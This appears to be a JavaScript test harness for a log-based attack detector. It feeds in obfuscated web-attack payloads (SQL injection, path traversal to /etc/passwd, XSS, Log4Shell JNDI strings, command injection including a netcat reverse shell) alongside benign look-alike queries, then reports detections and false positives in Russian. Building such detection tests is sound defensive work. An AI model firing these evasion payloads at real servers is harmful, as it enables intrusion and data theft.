'use strict';
const E = require('../js/engine.js');
const cases = [
  ['sqli', "/i?id=1' oR '1'='1"], ['sqli', '/i?id=1%252527%2520OR%25201%253D1'], ['sqli', '/i?id=1%0aUnIoN%0aSeLeCt%0a1,2,3%0afrom%0ausers'],
  ['sqli', '/i?id=1/*!50000union*/%20select%201,2'], ['sqli', '/i?id=1;WAITFOR%20DELAY%20%270:0:5%27'], ['sqli', "/i?id=1'||(select 1 from dual)||'"],
  ['sqli', '/i?id=-1+uni%6fn+sel%65ct+1,2,3+from+users'], ['sqli', '/i?name=admin%27--'],
  ['traversal', '/f?p=..%252f..%252f..%252fetc%252fpasswd'], ['traversal', '/f?p=..\\..\\..\\windows\\win.ini'], ['traversal', '/f?p=%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd'],
  ['xss', '/s?q=%3CsVg%20onload%3Dalert(1)%3E'], ['xss', '/s?q=%22%3E%3Cscript%3Ealert(1)%3C/script%3E'], ['xss', '/s?q=javascript%3Aalert(1)'],
  ['rce', '/c?x=%24%7Bjndi%3Aldap%3A%2F%2Fx%2Fa%7D'], ['rce', '/c?x=${${lower:j}ndi:ldap://x/a}'], ['rce', '/c?x=$(id)'], ['rce', '/c?x=|nc 1.2.3.4 4444 -e /bin/sh'],

  [null, '/s?q=union+of+soviet+socialist+republics'], [null, '/s?q=select+a+gift+from+our+shop'], [null, '/blog/how-to-use-sleep-timer'], [null, '/files/../index.html'], [null, '/s?q=or+1+equals+1'],
];
let hit = 0, miss = [], fp = [];
for (const [cls, url] of cases) {
  const line = `1.2.3.4 - - [20/Nov/2026:10:00:00 +0300] "GET ${url} HTTP/1.1" 200 10 "-" "Mozilla/5.0"`;
  const r = E.analyzeText(line, {});
  const f = r.findings.filter((x) => x.severity === 'high' || x.severity === 'medium');
  if (cls) { if (f.some((x) => x.type === cls)) hit++; else miss.push(cls + '  ' + url); }
  else if (f.length) fp.push(url + ' → ' + f[0].type);
}
const n = cases.filter((c) => c[0]).length;
console.log('Пойманы приёмы обхода: ' + hit + ' из ' + n);
console.log('Пропущены:\n  ' + (miss.join('\n  ') || 'нет'));
console.log('Ложные срабатывания на безобидных запросах: ' + (fp.length ? '\n  ' + fp.join('\n  ') : 'нет'));
